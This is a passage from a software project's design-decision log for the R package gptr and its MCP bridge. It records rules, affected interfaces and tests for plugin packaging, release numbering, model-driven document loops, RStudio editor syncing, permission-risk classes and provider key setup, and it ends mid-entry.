- Rule: the console prompt is `peter> ` in auto and `peter[<mode>]> ` in every other mode (it was
  `peter> ` in manual), and the banner names the mode only when it is not auto. `/mode`, `/status`
  and `/mcp serve` name it in every mode; the yolo notice stays.
- Contract-visible: 04 section 11.2 (`mode` row), 03 sections 6.8.1, 6.17 and the risk table;
  `?gptr_security`, `?peter`, `?gptr_mcp_serve`, the README, the vignettes, the cheat sheet, gptr
  Agent's README, NEWS 1.3.0, cran-comments.
- Tests: gptr-config "gptr_config() without arguments returns the effective settings" (auto, from
  the default layer); its layer tests set a user `manual` where they test tightening and save a
  tighter untrusted project mode without a warning. gptr-gateway "a fresh session takes the auto
  default; the mode setting chooses another (D-396)"; console-repl "the prompt and the banner
  name the mode only when it is not auto, the default (D-396)". mcp-server serves in `manual`
  where it tests refusals, and a restart without a mode setting serves in auto; NS-1 and the
  console tests that answer approvals open in `manual` (their pty waits read `peter[manual]> `),
  the others read `peter> ` in auto.

## D-397 - 1.3.1 gptr's MCP bridge lives in mcp-bridge/ (2026-11-27)
- Rule: the folder that D-372 and D-374 called `gptragent/` is `mcp-bridge/` (the maintainer's
  request): it is the gptr plugin for Claude Code and Codex as well as Biorouter's extension, so
  it is not named after Biorouter's id. `plugin/`, `extension/` and `bridge/` were not used: gptr
  already has plugins (P17), extensions (`ext-*`) and language bridges (P22). Texts that mean every
  host say "gptr's MCP bridge"; "gptr Agent" names the Biorouter extension only.
- Rule: the Biorouter contract keeps `gptragent` until Biorouter ships its rename (manifest name
  and entry point, console script, assets `gptragent.brxt` and `gptragent-X.Y.Z.brxt`, tools
  `gptragent__*`, skill `extension: gptragent`), as do the Python package `src/gptragent`,
  `GPTRAGENT_RSCRIPT`, `biorouter_gptr_attach()` and the CI artifact names. The planned rename to
  `gptr` (tools `gptr__r`, display name still "gptr Agent") waits for a Biorouter release that
  lists `gptr` as private and migrates installs: Biorouter's updater installs the first `.brxt`
  of releases/latest, so a gptr-named bundle on an older Biorouter would classify as public.
- Contract-visible: none in the R package; the vignette and cran-comments name the folder.
- Tests: the bundle built after the move is byte-identical to the one from dac45704 (aef1a872).

## D-398 - 1.3.1 Biorouter's id moves from gptragent to gptr (2026-11-27)
- Rule: on the maintainer's request Biorouter's extension becomes `gptr` (manifest name and entry
  point, tools `gptr__sessions`, `gptr__inspect`, `gptr__r`, skill `extension: gptr`; display name
  still "gptr Agent"), agreed with the Biorouter session. The source keeps `gptragent` until
  Biorouter's migration is in use; `build_brxt.py --name gptr` builds the same bundle under the
  new name from a renamed copy. An older Biorouter installs the first `.brxt` of releases/latest
  whatever its name (GitHub lists assets by name), so releases/latest carries only the
  gptragent-named bundle, and with the repository variable `GPTR_NAMED_BUNDLE` true the release
  job puts the gptr-named bundle on its own prerelease `bridge-vX.Y.Z`, which Biorouter's registry
  names. Later, when old clients are rare, the source moves to `gptr` and releases stop carrying
  `gptragent`.
- Rule: the names that were not Biorouter's move now: the Python package is `gptr_mcp_bridge`
  (`build_brxt.py` and `version.py` read it from pyproject's hatch target, no longer from the
  manifest name), serverInfo title "gptr's MCP bridge" (its name is the bundle's extension name,
  which Biorouter uses for an extension its config leaves unnamed), clientInfo and User-Agent
  `gptr-mcp-bridge`, the probe and risk marks, `GPTR_RSCRIPT` (reading `GPTRAGENT_RSCRIPT` too) and
  the test variables `GPTR_MCP_BRIDGE_LIVE*`. Kept: `biorouter_gptr_attach()` (user-called, the
  gptr 1.0/1.1 path) and the CI artifact names.
- Contract-visible: none in the R package.
- Tests: test_bundle (the renamed bundle and its serverInfo name), test_discovery
  (`GPTR_RSCRIPT`); both bundles install with `uv sync` and answer `initialize` through their entry
  points.

## D-400 - P37 The plugins start the bridge from a locked uv script (2026-12-04)
- Rule: `mcp-bridge/server.py` (PEP 723 header: Python 3.11 or later, no dependencies) puts
  `src/` on the path and runs `gptr_mcp_bridge.server.main`; `server.py.lock` is its uv lock
  (`uv lock --script server.py`). Claude Code runs `uv run --locked --script
  ${CLAUDE_PLUGIN_ROOT}/server.py`; Codex runs `uv run --locked --script server.py` with
  `cwd = "."` and keeps D-374's timeouts and `env_vars`. Replaces D-374's `uv run --no-project
  --python ">=3.11" --directory .../src python -m ...`, which Claude's plugin directory blocks
  ("Run `uv run` with `--locked` or `--frozen`"; `--frozen` is a no-op with `--no-project`) and
  holds (a server not started from a file). The `.brxt` bundles and their entry point are
  unchanged.
- Rule: uv 0.5.23 or later. Measured: 0.4.19 to 0.5.22 run with a warning that `--locked` is a
  no-op for scripts; older uv stops with "unexpected argument '--script'"; a stale lock stops with
  "needs to be updated". Agreed with P38 (gptr-compat), which owns `mcp-bridge/tests`.
- Contract-visible: none in the R package; the bridge README states the uv floor.
- Tests: test_plugins (exact launch lines; the server answers as each host starts it, offline,
  which also checks the lock). Evidence: progress/P37.md Task 2.

## D-401 - P37 Listing metadata in the plugin manifests (2026-12-04)
- Rule: the Claude manifest sets `icon` (`./assets/icon.png`, the gptr logo padded unchanged to a
  1200 px transparent square: the directory wants a 512 to 2048 px square PNG or JPEG and reads it
  once, at the first portal save), `privacyPolicyUrl` (the README's Privacy section on GitHub) and
  `supportUrl` (the issue tracker). The Codex manifest adds `skills: "./skills/"` and an
  `interface` block within the directory's final-submission limits (display name `gptr`, a
  27-character short description, developer `Wanjun Gu`, category "Data & Analytics", three
  default prompts, the same icon as logo and composer icon, website and privacy URLs). The Codex
  marketplace gets `interface.displayName` and the same category in place of "Coding".
- Contract-visible: none in the R package.
- Tests: `claude plugin validate mcp-bridge --profile directory --strict` reports nothing; Codex
  0.174.0 lists and loads the plugin. Evidence: progress/P37.md Tasks 2 and 4.

## D-402 - P37 The bridge README is the listing text (2026-12-04)
- Rule: Claude's directory shows `mcp-bridge/README.md` as the listing description, so it is
  written for users: requirements (uv floor, the apps that start local servers), serving, install,
  sample data with three prompts that run as written, the tools, what the bridge runs, reads and
  sends, privacy, troubleshooting, limits, support and security. The maintainer's release steps
  move unchanged to `dev/release/mcp-bridge.md`. The phrases `test_bundle` checks are kept.
- Contract-visible: none in the R package.
- Tests: test_bundle; the three prompts ran live in Codex. Evidence: progress/P37.md Tasks 3, 4.

## D-403 - P37 The directory tracks plugin-release (accepted, 2026-12-04)
- Rule (accepted by the maintainer 2026-12-04): Claude's directory tracks `plugin-release`, a protected
  branch that only fast-forwards to the commit of a published `bridge-vX.Y.Z` release, updated by
  the GitHub push webhook, with auto-publish off so the maintainer publishes each version. `main`
  is not tracked because every commit on the tracked branch is scanned and publishable, and main
  carries unreleased bridge code under the last released version.
- Contract-visible: none.
- Tests: none. The branch is created at the first 1.5.0 bridge release, on the maintainer's word;
  the release step is in dev/release/mcp-bridge.md. Packet: dev/directory/claude-directory.md.

## D-404 - P37 No OpenAI directory listing for now (2026-12-04)
- Rule: OpenAI's plugin directory (ChatGPT and Codex) lists remote MCP servers, and local (stdio)
  ones only for organizations its staff allowlist ("Local MCP submissions are limited to approved
  partners"). gptr's server is local by design, so Codex users keep installing from the
  repository's marketplace. The allowlisting request went through OpenAI's help center chat on
  2026-12-04 and was escalated to a human specialist; the answer is pending.
- Contract-visible: none.
- Tests: none. Packet: dev/directory/openai.md.

## D-405 - P37 Community listings: awesome-codex-plugins and the MCP Registry (proposed, 2026-12-04)
- Rule (proposed): list the Codex plugin in hashgraph-online/awesome-codex-plugins (one README line;
  its scan needs 75 of 100). Publish the bridge to PyPI as `gptragent` with each bridge release and
  register it in the official MCP Registry as `io.github.Broccolito/gptr` (`mcp-bridge/server.json`,
  ownership marker in the README), so any MCP client runs it with `uvx gptragent`. The wheel carries
  `r/attach.R`; `scripts/version.py` moves server.json's versions and `build_brxt.py` checks them.
  `.github/SECURITY.md` names the supported releases and the private reporting route.
- Contract-visible: none; `uvx gptragent` runs the same bridge as the bundles.
- Tests: the bridge suite and `build_brxt.py --check`; server.json against the 2025-12-11 schema;
  a built wheel answers `initialize` and lists the three tools; plugin-scanner 3.61.0 scores 86.
  Packet: dev/directory/community-listings.md.

## D-410 - P38 Records and serverInfo name the gptr that runs (2026-12-04)
- Rule: the discovery record's `gptr_version`, the record `r/attach.R` writes for gptr 1.0 and 1.1,
  and gptr's MCP `serverInfo`/`clientInfo` give the version of the loaded gptr namespace
  (`getNamespaceVersion("gptr")`), not `utils::packageVersion("gptr")`, which reads the installed
  files. After `install.packages("gptr")` without restarting R those name the new version while
  the old one runs: a gptr 1.1.0 session then advertised 1.3.2, and the bridge (1.4.0) turned off
  the read-only check it uses for gptr 1.0 and 1.1, so inspect and the session overview were
  refused; bridge 1.3.1's overview failed the same way. Found by the P38 matrix.
- Contract-visible: the record's fields, format and path are unchanged; only the value is right
  in that case. Ships in 1.5.0 of both the R package and the bridge (D-426); earlier bridges
  keep the old `r/attach.R`.
- Tests: test-mcp-advertise.R (a mocked installed version does not reach the record),
  mcp-bridge/tests/test_attach.py (a stub updated on disk under the loaded one), and the matrix
  check `upgraded_on_disk`.

## D-411 - P38 CI runs the bridge against published versions on either side (2026-12-04)
- Rule: the `live-versions` job of `mcp-bridge.yaml` runs the live bridge tests of this checkout's
  bridge against gptr 1.0.0, 1.1.0 and 1.3.0 (from CRAN, current or archived) and 1.2.0 (its tag;
  never on CRAN), and those of the published legacy bridge v1.3.1 (Biorouter's gptragent bundle,
  whose src/ and r/ are the tag's, checked byte for byte on 2026-12-04) against this checkout's
  gptr, one job per pairing. `live-cran` follows whichever gptr CRAN serves now, so 1.3.0 stays
  covered after R 1.5.0 replaces it there. Staging a bridge release needs all of them.
  `R/mcp-client.R`, which writes the record's version, joins the workflow's paths. The P38 matrix
  (`dev/progress/P38/compat_matrix.py`: bridges x gptr versions x Claude Code, Codex and
  Biorouter) is rerun before each bridge or R release.
- Contract-visible: none.
- Tests: the job's two steps ran locally on 2026-12-04 (1.0.0 and 1.2.0 installed into a private
  library; v1.3.1's live tests against this checkout's gptr: 12 tests OK).

## D-420 - P39 peter(until =): a document's improvement loop (2026-12-04)
- Rule: `peter(until =)` takes an R expression, kept unevaluated and evaluated in `envir`. A
  top-level call with `until` in a document (an Rmd or qmd chunk, a notebook cell, a script run
  with `source()`) runs rounds: the model edits the file, gptr runs the R code above the call
  again from the file in `envir` (eval_r(), plots captured off screen), then evaluates `until`.
  It stops when `until` is TRUE (also on entry: no model call), after `budget$runs` rounds
  (default 5), after two rounds in a row without improvement, or after a round that leaves the
  file unchanged. When `until` compares a value with a bound (`>`, `>=`, `<`, `<=`), that value is
  the score; only a round that improves it is kept, and any other round (no gain, an error, a
  change to the calling chunk, cell or line or anything after it) is undone by writing the best
  text back and running it again. Without a score every round that runs is kept. The first
  message names the document, the calling chunk and the rule and carries the code above the
  call; later ones report the score. A loop records no block and needs no recording consent.
- Rule: refused with `agents`, `parallel`, `background`, `.run = FALSE`, a classifier model,
  inside a run, outside a document, and under `Rscript` (R reads that script while it runs).
  A document open in RStudio or Positron is saved before the loop reads it. The call returns its
  session invisibly, NULL when no model was asked; each round prints one line.
- Contract-visible: the `peter()` formal `until` and the `budget` field `runs` (refused without
  `until`); the route `loop` (order 5) of builtin:documents.
- Tests: test-doc-loop.

## D-421 - P39 a finished until loop is not started again (2026-12-04)
- Rule: a loop that ended is recorded by document, prompt and `until`, with the SHA-256 of the
  code it left (the file's lines; a notebook's cell types and sources, so outputs a front end
  saves are not a change), beside the document sidecars (`.gptr/cache/tmp/loop-<sha1>.json`, else the user
  cache). While the document is unchanged a new run asks no model and says how the loop ended,
  so a second render, Restart and Run All, or `quarto preview` rendering the edited file again
  starts no new loop. `replay = "live"` starts it again; under `replay = "replay"` a loop only
  evaluates `until`. A loop stopped by the permission gate or an interrupt is not recorded.
- Contract-visible: none beyond D-420.
- Tests: test-doc-loop (record, replay modes).

## D-422 - P39 an until loop's re-run is gated as the model's code (2026-12-04)
- Rule: the re-run executes code the model wrote, so gptr gates it as an `r` call of the session
  that nobody can approve at that moment, through the session's policies (mode, rules, critical,
  secret and protect), as the idle gate of served R does (IC-57). Auto and yolo run it; a policy
  that would ask or deny stops the loop, the best text is written back and the reason is said.
  Restoring the best version runs code that the person ran or the gate allowed, so it is not
  gated again. `gptr.unsafe_no_permissions` skips the gate, as everywhere.
- Contract-visible: none beyond D-420.
- Tests: test-doc-loop (a re-run that would need approval in edits mode).

## D-423 - P39 an until loop edits the notebook open in its kernel (2026-12-04)
- Rule: IC-50 (never write a notebook open in its Jupyter kernel) stays for recording; an until
  loop's purpose is to edit that notebook, so its rounds and restores write it. In a loop,
  gptr's edit tool edits a notebook's code cells by their source text (each `oldText` once in one
  code cell), not the JSON. JupyterLab and Jupyter Notebook show the round lines and, on their
  next save, a "File Changed" dialog whose Revert loads the edits; with jupyter-collaboration
  JupyterLab shows the edits live, but the running cell loses its output at the first change. In
  a notebook the first message says that the edit tool matches cell source text, not JSON. CLI routes that edit files natively
  (Codex, Claude Code) are checked by the loop's protected-tail rule after each round.
- Contract-visible: the doc.edit service's loop branch.
- Tests: test-doc-loop (notebook in a kernel).

## D-424 - P39 an until loop in RStudio shows each change and prints its lines (2026-12-04)
- Rule: RStudio reloads a file changed on disk only when its window gains focus, so after each
  round, and after a restore, gptr writes the file's text into the document's editor buffer and
  saves it, when that editor is active and still holds the text the loop last showed there (a
  buffer the person changed is left alone). The loop's own lines (`peter(until =): Round ...`)
  are printed through gptr's console writer, not signalled as messages: RStudio's inline chunk
  output takes every message and drops a chunk's messages once its code drew on an off-screen
  device, as each re-run does (seen live; plain `pdf(NULL); plot(1:3); dev.off()` does the same).
  `gptr.quiet` still silences them. In RStudio or Positron without rstudioapi, the refusal names
  the package.
- Contract-visible: none beyond D-420 (the lines were never part of the condition contract).
- Tests: test-doc-loop (RStudio buffer, printed lines under a handler that takes messages,
  rstudioapi refusal); test-doc-locate (an R Markdown chunk run while the console has focus).

## D-425 - P39 an until loop leaves earlier peter() calls out of its re-runs (2026-12-04)
- Rule: the code a loop sends with its brief and runs again each round leaves out the statements
  above the call that call `peter()` (or a harness) and their recorded blocks: run again from the
  loop's re-run, which no document locates, a plain call would ask its model every round and an
  earlier loop would refuse. A loop's record is keyed also by the call's place counted from the
  document's end (the protected tail's length, which no round changes), so two identical loop
  calls in one document keep a record each. The records of documents outside any `.gptr/` are
  temporary files for `gptr_cache()` (`prune` by age, `clear`), as those inside one already were.
  The loop keeps the best version as `doc_read()`'s record and writes it back with `doc_write()`.
  A decision-only model is refused by the session's own check (IC-74) on the first round, before
  any request, instead of by the loop (the loop's file sits in layer L4 of the doc area).
- Contract-visible: `gptr_cache("prune"|"clear", "tmp")` also removes those loop records; a
  classifier loop's refusal is the kernel's "decision-only (classifier) model" error.
- Tests: test-doc-loop (an earlier `peter()` call, two loops, two identical loops, the cache, a
  classifier model); test-arch-layers (`doc-loop.R` in the layer table).

## D-426 - 1.5.0 One version number for the R package and the bridge (2026-12-04)
- Rule: the R package and gptr's MCP bridge share one version number at each joint release
  (1.5.0, 1.6.0, ...); a fix to only one of them raises just its patch number (for example bridge
  1.5.1 while R stays 1.5.0), and a published version is never reused. They stay separate GitHub
  releases with Latest disabled, and GitHub Latest stays on the legacy `v1.3.1` for older
  Biorouter updaters. The maintainer chose one announced number; it replaces PR #134's fully
  independent numbering, under which this release was planned as R 1.4.0 and bridge 1.5.0.
  Bridge 1.4.0 is published (prerelease `bridge-v1.4.0`, 2026-12-03) and stays as it is, so 1.5.0
  is the first number both can take: R goes from 1.3.2 to 1.5.0. Neither 1.3.2 nor 1.4.0 was
  released as an R package (CRAN has 1.3.0; no tag), and CRAN accepts a skipped version.
- Contract-visible: DESCRIPTION's `Version`; the bridge's manifests, package and lock through
  `scripts/version.py`; NEWS, one `# gptr 1.5.0` section; CLAUDE.md "Release policy".
- Tests: the bridge suite, 148 OK; `build_brxt.py --check --previous` against v1.3.1's
  `gptragent.brxt`, and the gptr-named build against bridge-v1.4.0's `gptr-1.4.0.brxt`, both pass.

## D-427 - 1.5.0 One GitHub release per version, no legacy path (2026-12-05)
- Rule (the maintainer's decisions, 2026-12-05): gptr 1.5.0 is re-cut as one GitHub release
  `v1.5.0`, marked Latest, with `gptr_1.5.0.tar.gz`, `gptr.brxt` and `SHA256SUMS`; the R package
  and the bridge stay 1.5.0 though the bundle's bytes change. From then on every release is
  `vX.Y.Z`, marked Latest, with the current R source archive, `gptr.brxt` and `SHA256SUMS`;
  D-426's shared number and patch rule stand. No `bridge-vX.Y.Z` prereleases, gptragent-named
  bundles, Latest pinned to `v1.3.1`, `GPTR_NAMED_BUNDLE` gate or legacy-bundle check.
- Rule: gptr counts as never installed in Biorouter before; users reinstall. Biorouter dropped
  "<Name> Agent" names, so the extension's id and display name are both `gptr` (manifest name,
  display name and entry point, the pyproject project and its only script, serverInfo name, skill
  `extension: gptr`, tools `gptr__*`), installed from Biorouter's marketplace or with
  `biorouter extension install gptr.brxt` (stable download
  `https://github.com/Broccolito/gptr/releases/latest/download/gptr.brxt`); it stays a public
  extension. `GPTRAGENT_RSCRIPT`, `build_brxt.py --name` and the copy `gptr-X.Y.Z.brxt` are gone;
  `--previous` checks against the newest earlier `vX.Y.Z` release with a `gptr.brxt`. server.json's
  PyPI identifier follows the project name, `gptr` (free on PyPI, checked 2026-12-05). Claude Code
  and Codex keep the plugin `gptr`. The published v1.3.x, `bridge-v1.4.0` and `bridge-v1.5.0` stay
  as history, not install paths; NEWS for 1.3.1 and older is unchanged.
- Amends: D-372 and D-374 (the `gptragent` id, names and assets), D-397's second rule, D-398
  (whole), D-403's `bridge-vX.Y.Z` (the branch follows `vX.Y.Z` releases), D-405's PyPI name,
  D-411's legacy bridge v1.3.1 pairing, and D-426's separate releases with Latest disabled and on
  `v1.3.1`.
- Contract-visible: none in the R package (`?gptr_mcp_serve` names Biorouter's gptr extension);
  CLAUDE.md and AGENTS.md "Release policy", dev/release/mcp-bridge.md, `mcp-bridge.yaml`.
- Tests: mcp-bridge/tests: test_bundle (name, display name and entry point `gptr`; SHA256SUMS lists
  `gptr.brxt` only; a forward release with the same name and skills passes `--previous`),
  test_plugins (serverInfo name `gptr`), test_discovery (`GPTR_RSCRIPT`).

## D-428 - P39 an until loop keeps the RStudio editor in step (2026-12-05)
- Rule (G13; amends D-424): RStudio reloads a clean buffer from disk on its own, not only when its
  window gains focus: 500 ms after the editor gains focus (gptr's own `modifyRange` focuses it),
  and on a file change of the active document when the Files pane lists its folder or the open
  project holds it; a check within 1 s of the last is skipped. Its save may also change the text
  (a project's `StripTrailingWhitespace`). D-424's loop took any buffer other than the text it
  last wrote for the person's and never wrote again, so after one such reload or save the editor
  could keep round 1 while the file held round 2. Now, after each round and restore, the loop
  reads the editor of its document by id (`getSourceEditorContext(id)`, rstudioapi 0.14), active
  or not: a buffer that holds the file is in step; one that holds the text the loop last showed
  is rewritten, read back and saved only if it then holds the file; the text shown is the file
  read again after the save. Any other buffer is still the person's and left alone.
- Contract-visible: none.
- Tests: test-doc-loop (RStudio reloads the file in round 1; a save that strips trailing
  whitespace while another editor is active; a write the editor did not apply is not saved).

## D-429 - P39 an until loop keeps the RStudio editor in step across reloads and typing (2026-12-06)
- Rule (G16; amends D-428): RStudio may reload the buffer from disk between two edits of one
  round (the editor regains focus, a watched folder changes), so the buffer held neither the text
  the loop last showed nor the file, and D-428 took it for the person's. The loop now notes the
  file's text after each tool call on every route (a `tool_execution_end` hook while it runs:
  gptr's own tools, those it serves to the claude and codex CLIs, and Codex's own file changes
  and commands); a buffer that holds any version noted since the loop began is rewritten as in
  D-428. Any other buffer is still the person's.
- Rule (G17): a loop that changed the file and ends with the person's text in the open editor
  says so and leaves a marker by the document (the file's hash, beside the loop records). The
  next run from the editor would save that text, which may be older, over the loop's result, so
  while the file is as the loop left it and the editor does not hold it, that run refuses once
  (`gptr_error_doc_write`), saying how to keep either; the run after it saves the editor's text
  as before. A loop that left the file as it found it leaves no marker.
- Residual: a person's filter `-hook:tool_execution_end` also drops the loop's hook, and the loop
  then behaves as under D-428 (the editor may stay behind; G17's guard still holds). A marker that
  no later loop run consumed can refuse one unrelated run while the file is unchanged.
- Contract-visible: the refusal and the loop's last line; `gptr_cache("prune" | "clear", "tmp")`
  also removes the markers (`loop-*.json`, as the records).
- Tests: test-doc-loop (RStudio reloads between two edits of a round; text typed during a loop is
  saved over its result only on a second run, and by the next run when the loop changed nothing).
  Live in RStudio 2026.11.1 (dev/progress/P39.md): both cases, and eight earlier cases unchanged.

## D-430 - 1.5.0 The version moves only on the maintainer's word (2026-12-06)
- Rule (the maintainer's decision, 2026-12-06): the version number the R package and the bridge
  share moves only when the maintainer names a new one. A fix to either goes into the current
  release under the same number: the `vX.Y.Z` tag moves to the fixed commit on `main`, the
  changed assets and `SHA256SUMS` are replaced on the same GitHub release, and its notes name the
  new source commit. An asset whose bytes did not change stays, so an R-only fix leaves
  `gptr.brxt`, whose digest Biorouter pins, as it is; Biorouter's maintainers hear first when it
  must change. A number CRAN or another registry already has takes no fix; the maintainer then
  names a new one. First applied to D-429, shipped in gptr 1.5.0.
- Amends: D-426's patch rule (a fix to one of them raises its patch number; a published version
  is never reused) and its restatement in D-427.
- Deferred: the bridge's README still states D-426's patch rule. `gptr.brxt` packs that README,
  so it changes with the bridge's next bundle.
- Contract-visible: none in the package; CLAUDE.md and AGENTS.md "Release policy",
  dev/release/mcp-bridge.md, the docstring of mcp-bridge/scripts/version.py.
- Tests: none (release process).

## D-431 - P40 /goal and /loop: loops with a rule in words (2026-12-06)
- Rule: a `peter()` call whose literal prompt (written in the call, before interpolation; at
  `peter>` the command line) starts with `/goal` or `/loop` and a space is a loop; computed text
  is never a command (`call$literal`). `/goal <condition>` works toward the condition and asks a
  judge after every round (D-432); `/loop <prompt>` repeats the prompt and asks none. One driver,
  the `loop` route's `loop_run()`, serves `until`, `/goal` and `/loop`; only the check after a
  round differs. Every loop stops at `budget$runs` rounds (default 5), after a round that changes
  nothing and after a round that does not leave the session idle; `until` keeps D-420's other
  stops. Refused before the first round: an empty condition or prompt, a leading duration of
  `/loop` (`/loop 5m ...`: rounds are not timed), and `until` with either.
- Amends: D-420. `budget$runs` without a loop is now ignored, not refused, so the console call's
  budget caps the loops typed at its prompt.
- Residual: a prompt built by `do.call(peter, list("/goal ..."))` reaches `peter()` as a constant
  and counts as written in the call; R cannot tell the two apart.
- Contract-visible: the `gptr_call` binding `literal` (04 §7.8); the route `loop` also matches a
  literal `/goal` or `/loop` prompt; the `budget$runs` refusal is gone.
- Tests: test-doc-loop (refusals, the computed prompt, the cap, a duration is /loop's alone).

## D-432 - P40 the judge of /goal (2026-12-06)
- Rule: the `loop.judge` service (P40) is one confined, tool-less request on the call's or
  session's model in a coaching child (gptr_coach()'s judge role: no recording, no store, not
  `gptr_last()`, Codex with its output schema, claude without tools), its usage charged to the
  worker session (before a document's first round, when there is none, to the session-less log
  of `gptr_usage()`). It reads as quoted, untrusted evidence the condition, the round and cap, the
  round's answer, the tool calls and results of the loop's rounds so far (as a conversation
  shows them: a round that rightly changes nothing still shows what earlier rounds did; on a CLI
  route, whose session holds only the CLI's answers, the calls it made to gptr's MCP server, kept
  by the loop from their start and end events) and, in
  a document, the printed output of gptr's re-run of the version kept; the tool calls and the
  output are clipped from the start, so the latest results survive. It answers `met`, `not_met` or `impossible` (also when the round asks
  the person for something) with one sentence; `not_met` sends the next round with that sentence
  quoted as the judge's assessment, not the person's words. The judge rules on every round
  before the no-change stop. A model the judge cannot use (a router, another process adapter) is
  refused before the first round; a judge that gives no verdict (its session did not end idle,
  or its reply is not the JSON asked for) stops the loop with `gptr_error_provider`.
- Contract-visible: the service `loop.judge` (04 §7.0); `child_clip(tail = TRUE)`.
- Tests: test-doc-loop (met on re-run output, impossible, met on a round without a tool, no
  verdict, a failed round judged on the version kept), test-console-repl, test-gptr-child.

## D-433 - P40 where /goal and /loop run (2026-12-06)
- Rule: at D-420's document sites `/goal` and `/loop` run D-420's document loop: the model edits
  the code above the call, gptr runs it again from the file, keeps every round that runs (there
  is no score) and restores one that fails, with D-421's record, D-422's gate, D-423's notebook
  edits and D-424/D-428/D-429's RStudio display. After D-421's record and replay checks, a
  document `/goal` runs the code above once and asks the judge; a goal met on entry asks no more
  and records nothing. A call in no document (the R console, `peter>`, `Rscript -e`) runs its
  rounds as turns of one session, where a round that calls no tool of that session changed
  nothing, and ignores `replay`; a call in a document anywhere else is refused as `until` is. At
  `peter>`, `/goal` and `/loop` send their line as such a call, so the rounds render, steer and
  stop as console turns. Each round prints one line (`peter(/goal): ...`); the brief asks the
  model to print or state the values the goal is judged by.
- Contract-visible: the console commands `/goal` and `/loop` (usage without text); the printed
  lines.
- Tests: test-doc-loop (Rmd under knitr, sourced script, session loops), test-console-commands,
  test-console-repl (`/goal` at `peter>` capped by the console's budget). Live in
  dev/progress/P40.md.

## D-434 - P40 a structured answer in a code fence is read (2026-12-06)
- Rule: a final answer for `.opts = list(returns = <schema>)` that is one code fence (a model
  wrote ```` ```json ... ``` ```` despite the instruction) is read as the fence's content, then
  parsed and validated as before. Live, Claude Haiku as the judge of `/goal` fenced every reply,
  so every round read as "no verdict".
- Amends: INFRA-25 (the final text parsed as JSON).
- Contract-visible: 04's `.opts$returns`.
- Tests: test-agent-run.

## D-435 - A write into a directory has the class of a file in it (2026-12-28)
- Rule: in `risk_target()` the class `critical` (the project, home, tempdir(), a drive root) holds
  only for a delete. A read or a write of such a directory has the class of a file inside it, so
  `unzip("a.zip")` in the project is level 2, into home or `/` level 3. `untar()` and `unzip()`
  read as plain writes; only `list = TRUE` without `tar =`, `unzip =` or `extras =` is a read.
  An unattended denial shows `format(risk)`.
- Replaces: the special cases of PRs #150, #151, #153 and #155.
- Accepted loss: `untar(f, tar = "<command>")` is a level-2 write; `chmod -R` on the project runs
  in `auto`.
- Tests: test-perm-classify, test-perm-gate, test-agent-dispatch.

## D-436 - A bare q is a column, not a call (2026-12-28)
- Rule: `eval_guard()` flags `q` and `quit` where they are called, looked up as a function or given
  another name (`g = q`), not as any other value.
- Amends: IC-67.
- Tests: test-eval-guard, test-eval-core.

## D-437 - gptr_setup(): one call sets up any provider (2026-12-28)
- Rule: `gptr_setup()` (`auth-setup.R`, export 67) asks for or takes address, consent, key and default
  model, in that order, for every provider, the CLIs included, so the consent names the address that is
  used. `/setup` calls it. A key is text or the path of a file: a `.env` value of one of the provider's
  variables, else the one line of a file, without its quotes, when that assigns nothing. `=` at the end
  of a line is base64 padding, no assignment. A path that names no file (from its start, or `.txt`,
  `.env` or `.key` at its end) and the name of a variable are refused as a key; an error repeats neither.
- A call that stops before the key is stored (consent declined, cancelled, key refused, error) puts back
  the address and the key there were.
- From model code only `provider` may be given, and a person must be present. This holds for
  `gptr_setup()`; in `yolo` mode model code can write the same settings with `gptr_config()`, as before.
- Every value given as `key` is registered for redaction first. So is each word of a `!` line that names
  `gptr_setup` when it can be a key (20 characters or more that are no variable, address, provider or
  model), because R repeats a mistyped call in its error and a line that does not parse never runs. The
  lines of a wrong key file are not registered.
- Contract-visible: 04 `gptr_setup()`; message class `setup`; `TRUE` carries `model` when a chat model
  was saved, which `/setup` reads to switch the open session.
- Tests: test-auth-setup, test-console-commands, test-console-repl (no key in the session file, the
  document or the requests), test-env-history.

## D-438 - A key set up in this session comes first (2026-12-28)
- Rule: `provider_credential()` and the workers' environment read this session's credential record
  before the vault. `gptr_setup()` keeps such a record when a key that `gptr_env()` or the environment
  loaded would come before the one just stored; the next R session has the order of 03 section 8 again.
  A key that the check answers with 401 or 403 is not stored, and the one before it stays.
- Amends: 03 section 8, 04 section 7.5.
- Tests: test-auth-setup, test-auth-childenv.

## D-439 - Short consent and errors that name the call (2026-12-28)
- Rule: the consent question names the provider's label, its origin and what goes there in one
  sentence, with variants for a listing, a sub-agent, `context = "none"` and a System 1 provider;
  `?gptr_egress` has the whole list. `how_to_ack` is `gptr_setup("<id>", ack = TRUE)`. A missing key,
  address or model names the provider and the `gptr_setup()` call, not variables. The `egress_ack`
  message is gone: the question already says "from now on".
- Amends: IC-71 (`egress_ack`), D-210, D-307.
- Tests: test-gptr-config, test-provider-registry, test-provider-model-discovery.

## D-440 - Provider labels; gptr_login() shares the setup path (2026-12-28)
- Rule: `gptr_provider()` takes `label`, by default the id. `compat$base_url_label` names the address a
  provider needs (Azure, Bedrock, vLLM). `gptr_login()` for a provider asks as `gptr_setup()` does,
  without the network check and the model step; it refuses a provider that takes no key. The load-time
  callback `provider_target` is gone.
- Contract-visible: 04 `gptr_provider()`, section 9 provider row, `gptr_login()`.
- Tests: test-provider-registry, test-auth-setup, test-auth-oauth.

## D-441 - The first peter() starts, or offers every provider (2026-12-28)
- Rule: a new interactive console opens without a question when `model_default("chat")` finds a model,
  an installed Claude Code or Codex included, and its banner names that model. Otherwise it runs
  `gptr_setup()` and returns to R when that leaves no model. The menu of two CLIs, its login probes and
  the printed manual setup are gone. Enter still cancels the choice.
- Contract-visible: 03 section 6.17, 04 sections 6.1.1 and 7.5.
- Tests: test-console-setup.

## D-442 - A decision asked without a model goes to the System 1 default (2026-12-28)
- Rule: a `peter()` call with a prompt and `choices`, `levels`, `min_confidence`, `uncertain`, a
  `threshold` other than 0.5 or `.opts$system1_images`, without `model =` and without a session, uses
  `model_default("system1")` when there is one, an `emulate:` setting included. The provider's consent is
  asked as before. Without a default the error names `gptr_setup("jev")`. On a session or with a chat
  `model =`, `agents =` or `parallel =`, the refusal of D-250 stays.
- Amends: IC-74, D-250.
- Contract-visible: 04 section 6.1.1.
- Tests: test-gptr-gateway.

## D-443 - An outside agent is told how to set up a provider (2026-12-28)
- Rule: the MCP server's instructions for a client served `r` or `inspect` end with a guide: ask the user
  for consent, never read the key, run `gptr_setup()` through `Rscript` with the key file's path or
  `Sys.getenv("NAME")`, and without a shell ask the user. The idle refusal of code that calls
